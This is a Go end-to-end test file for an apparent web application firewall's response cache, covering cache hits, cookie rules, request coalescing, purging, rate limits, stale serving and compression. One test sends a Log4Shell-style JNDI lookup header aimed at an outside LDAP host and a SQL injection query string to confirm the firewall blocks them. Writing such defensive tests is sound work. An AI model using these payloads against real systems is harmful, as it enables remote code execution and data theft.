//go:build e2e

package e2e

import (
	"compress/gzip"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"
)

// cacheBackend answers each path with its own Cache-Control and counts
// the requests per path.
type cacheBackend struct {
	mu    sync.Mutex
	calls map[string]int
}

func (b *cacheBackend) count(path string) int {
	b.mu.Lock()
	defer b.mu.Unlock()
	return b.calls[path]
}

func startCacheBackend(t *testing.T) (*cacheBackend, string) {
	t.Helper()
	b := &cacheBackend{calls: map[string]int{}}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b.mu.Lock()
		b.calls[r.URL.Path]++
		n := b.calls[r.URL.Path]
		b.mu.Unlock()
		switch r.URL.Path {
		case "/static/app.js":
			w.Header().Set("Cache-Control", "public, max-age=60")
			w.Header().Set("ETag", `"v1"`)
		case "/static/style.css":
			// For browsers and CDNs, but not shared with users who have
			// credentials.
			w.Header().Set("Cache-Control", "max-age=60")
		case "/static/session.js":
			w.Header().Set("Cache-Control", "max-age=60")
			w.Header().Set("Set-Cookie", "session=new")
		case "/static/slow.js":
			time.Sleep(300 * time.Millisecond)
			w.Header().Set("Cache-Control", "max-age=60")
		default:
			w.Header().Set("Cache-Control", "max-age=60")
		}
		w.Header().Set("Content-Type", "text/plain")
		fmt.Fprintf(w, "%s #%d cookie=%q", r.URL.Path, n, r.Header.Get("Cookie"))
	}))
	t.Cleanup(srv.Close)
	return b, srv.URL
}

func checkCache(t *testing.T, r response, status int, xcache, body string) {
	t.Helper()
	if r.StatusCode != status || r.Header.Get("X-Cache") != xcache || body != "" && r.body != body {
		t.Errorf("got %d X-Cache=%q %q, want %d %q %q", r.StatusCode, r.Header.Get("X-Cache"), r.body, status, xcache, body)
	}
}

// TestCache runs prismwaf with -cache for /static/*: responses are served
// from the cache after the first request, only after the WAF has checked
// each request, and only to the users they may go to. Concurrent requests
// for a missing response make one backend request, and the admin
// listener purges the cache.
func TestCache(t *testing.T) {
	backend, url := startCacheBackend(t)
	admin := freeAddr(t)
	w := startWAF(t, wafOptions{backend: url, args: []string{
		"-cache", "-cache-path", "/static/*", "-cache-admin-listen", admin,
	}})
	w.waitLog(t, `msg="cache enabled"`, "size=256MB", "max_object=10MB", "paths=[/static/*]", "admin="+admin)
	c := w.client(t, nil)

	checkCache(t, c.get("/static/app.js"), 200, "MISS", `/static/app.js #1 cookie=""`)
	r := c.get("/static/app.js")
	checkCache(t, r, 200, "HIT", `/static/app.js #1 cookie=""`)
	if r.Header.Get("Age") == "" || r.Header.Get("ETag") != `"v1"` || r.Header.Get("Content-Type") != "text/plain" {
		t.Errorf("hit headers %v", r.Header)
	}
	checkCache(t, c.get("/static/app.js", "If-None-Match", `"v1"`), 304, "HIT", "")
	// Public: also for users with a cookie.
	checkCache(t, c.get("/static/app.js", "Cookie", "session=alice"), 200, "HIT", `/static/app.js #1 cookie=""`)
	// Other paths are not cached.
	checkCache(t, c.get("/page"), 200, "BYPASS", "")
	checkCache(t, c.get("/page"), 200, "BYPASS", "")
	if n := backend.count("/static/app.js"); n != 1 {
		t.Errorf("backend got /static/app.js %d times", n)
	}

	// The WAF checks every request before the cache: an attack on a
	// cached URL is blocked and logged.
	if r := c.get("/static/app.js", "X-Api-Version", "${jndi:ldap://203.0.113.9/a}"); r.StatusCode != http.StatusForbidden || r.Header.Get("X-Cache") != "" {
		t.Errorf("attack: %d %q", r.StatusCode, r.Header.Get("X-Cache"))
	}
	if r := c.get("/static/app.js?id=1%27%20OR%20%271%27=%271"); r.StatusCode != http.StatusForbidden {
		t.Errorf("SQL injection: %d", r.StatusCode)
	}
	if events := w.events(t); len(events) != 2 || events[0].Reason != "signature" || events[1].Reason != "signature" {
		t.Errorf("audit events %+v", events)
	}

	// Without public, a response is neither stored for nor served to a
	// user with a cookie.
	checkCache(t, c.get("/static/style.css", "Cookie", "session=alice"), 200, "MISS", `/static/style.css #1 cookie="session=alice"`)
	checkCache(t, c.get("/static/style.css"), 200, "MISS", `/static/style.css #2 cookie=""`)
	checkCache(t, c.get("/static/style.css"), 200, "HIT", `/static/style.css #2 cookie=""`)
	checkCache(t, c.get("/static/style.css", "Cookie", "session=bob"), 200, "MISS", `/static/style.css #3 cookie="session=bob"`)
	// A response that sets a cookie is never stored. (Another client, as
	// clients keep cookies.)
	for i := range 2 {
		fresh := w.client(t, nil)
		checkCache(t, fresh.get("/static/session.js"), 200, "MISS", fmt.Sprintf(`/static/session.js #%d cookie=""`, i+1))
	}

	// 10 concurrent requests for a missing response: one goes to the
	// backend, the others wait for it.
	var wg sync.WaitGroup
	var hits atomic.Int32
	for range 10 {
		wg.Go(func() {
			r := c.get("/static/slow.js")
			if r.StatusCode != 200 || r.body != `/static/slow.js #1 cookie=""` {
				t.Errorf("slow: %d %q", r.StatusCode, r.body)
			}
			if r.Header.Get("X-Cache") == "HIT" {
				hits.Add(1)
			}
		})
	}
	wg.Wait()
	if n := backend.count("/static/slow.js"); n != 1 || hits.Load() != 9 {
		t.Errorf("backend got /static/slow.js %d times, %d hits", n, hits.Load())
	}

	// The admin listener; the main listener does not serve it.
	adminGet := func(method, path string) (int, map[string]any) {
		req, _ := http.NewRequest(method, "http://"+admin+path, nil)
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		defer resp.Body.Close()
		var v map[string]any
		b, _ := io.ReadAll(resp.Body)
		json.Unmarshal(b, &v)
		return resp.StatusCode, v
	}
	if code, v := adminGet("GET", "/cache/stats"); code != 200 || v["entries"] != 3.0 || v["hits"] != 13.0 {
		t.Errorf("stats: %d %v", code, v)
	}
	if r := c.get("/cache/stats"); strings.Contains(r.body, "entries") {
		t.Errorf("stats on the main listener: %q", r.body)
	}
	if code, v := adminGet("POST", "/cache/purge?path=/static/app.js"); code != 200 || v["purged"] != 1.0 {
		t.Errorf("purge: %d %v", code, v)
	}
	w.waitLog(t, `msg="cache purged"`, "path=/static/app.js", "purged=1")
	checkCache(t, c.get("/static/app.js"), 200, "MISS", `/static/app.js #2 cookie=""`)
	if _, v := adminGet("POST", "/cache/purge?path=/*"); v["purged"] != 3.0 {
		t.Errorf("purge all: %v", v)
	}
	checkCache(t, c.get("/static/slow.js"), 200, "MISS", `/static/slow.js #2 cookie=""`)
}

// TestCacheWithRateLimit checks that cached responses count towards the
// rate limits, as the WAF comes first.
func TestCacheWithRateLimit(t *testing.T) {
	backend, url := startCacheBackend(t)
	w := startWAF(t, wafOptions{backend: url, args: []string{"-cache", "-rate-limit", "3/1m"}})
	c := w.client(t, nil)
	for _, want := range []string{"MISS", "HIT", "HIT"} {
		checkCache(t, c.get("/static/app.js"), 200, want, `/static/app.js #1 cookie=""`)
	}
	if r := c.get("/static/app.js"); r.StatusCode != http.StatusTooManyRequests {
		t.Errorf("fourth request: %d", r.StatusCode)
	}
	if n := backend.count("/static/app.js"); n != 1 {
		t.Errorf("backend got %d requests", n)
	}
}

// TestCacheStaleAndCompress checks the reuse of expired responses with a
// real backend: revalidated with 304, served while fetched again, and
// served when the backend is down; and that text is sent gzip compressed.
func TestCacheStaleAndCompress(t *testing.T) {
	var calls atomic.Int32
	text := strings.Repeat("console.log('hello');\n", 200)
	backend := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		n := calls.Add(1)
		w.Header().Set("Content-Type", "application/javascript")
		switch r.URL.Path {
		case "/static/app.js":
			w.Header().Set("Cache-Control", "public, max-age=1")
			w.Header().Set("ETag", `"v1"`)
			if r.Header.Get("If-None-Match") == `"v1"` {
				w.WriteHeader(http.StatusNotModified)
				return
			}
			fmt.Fprint(w, text)
		case "/static/swr.js":
			w.Header().Set("Cache-Control", "public, max-age=1, stale-while-revalidate=60")
			fmt.Fprintf(w, "swr #%d", n)
		}
	}))
	defer backend.Close()
	w := startWAF(t, wafOptions{backend: backend.URL, args: []string{
		"-cache", "-cache-compress", "-cache-stale-if-error", "1h",
	}})
	w.waitLog(t, `msg="cache enabled"`, "stale_if_error=1h0m0s", "compress=true")
	c := w.client(t, nil)

	gunzip := func(r response) string {
		t.Helper()
		zr, err := gzip.NewReader(strings.NewReader(r.body))
		if err != nil {
			t.Fatalf("not gzip: %v %q", r.Header, r.body)
		}
		b, _ := io.ReadAll(zr)
		return string(b)
	}
	r := c.get("/static/app.js", "Accept-Encoding", "gzip")
	if r.Header.Get("X-Cache") != "MISS" || r.Header.Get("Content-Encoding") != "gzip" || len(r.body) >= len(text)/4 || gunzip(r) != text {
		t.Fatalf("compressed: %v, %d bytes", r.Header, len(r.body))
	}
	checkCache(t, c.get("/static/app.js"), 200, "HIT", text)

	time.Sleep(1100 * time.Millisecond)
	// Expired: the backend answers the If-None-Match of PrismWAF with 304.
	r = c.get("/static/app.js", "Accept-Encoding", "gzip")
	if r.StatusCode != 200 || r.Header.Get("X-Cache") != "REVALIDATED" || gunzip(r) != text {
		t.Errorf("revalidated: %d %v", r.StatusCode, r.Header)
	}
	checkCache(t, c.get("/static/swr.js"), 200, "MISS", "swr #3")
	time.Sleep(1100 * time.Millisecond)
	// Served stale while it is fetched in the background.
	checkCache(t, c.get("/static/swr.js"), 200, "STALE", "swr #3")
	for deadline := time.Now().Add(5 * time.Second); ; time.Sleep(20 * time.Millisecond) {
		if r := c.get("/static/swr.js"); r.Header.Get("X-Cache") == "HIT" {
			checkCache(t, r, 200, "HIT", "swr #4")
			break
		}
		if time.Now().After(deadline) {
			t.Fatal("not refreshed in the background")
		}
	}

	// The backend goes down: the expired response is served instead of
	// 502.
	backend.Close()
	time.Sleep(1100 * time.Millisecond)
	checkCache(t, c.get("/static/app.js"), 200, "STALE", text)
	if r := c.get("/static/other.js"); r.StatusCode != http.StatusBadGateway {
		t.Errorf("not cached: %d", r.StatusCode)
	}
}

func TestCacheFlags(t *testing.T) {
	for _, tc := range []struct {
		args []string
		want string
	}{
		{[]string{"-cache-size", "1GB"}, "-cache-* options require -cache"},
		{[]string{"-cache-compress"}, "-cache-* options require -cache"},
		{[]string{"-cache", "-cache-stale-if-error", "-1s"}, "must not be negative"},
		{[]string{"-cache-admin-listen", "127.0.0.1:0"}, "-cache-* options require -cache"},
		{[]string{"-cache", "-cache-size", "lots"}, "-cache-size: invalid size"},
		{[]string{"-cache", "-cache-size", "1MB", "-cache-max-object", "2MB"}, "must not exceed the cache size"},
		{[]string{"-cache", "-cache-path", "static"}, "must start with /"},
	} {
		out, err := runWAF(t, tc.args...)
		if err == nil || !strings.Contains(out, tc.want) {
			t.Errorf("%q: %v, output %s", tc.args, err, out)
		}
	}
}
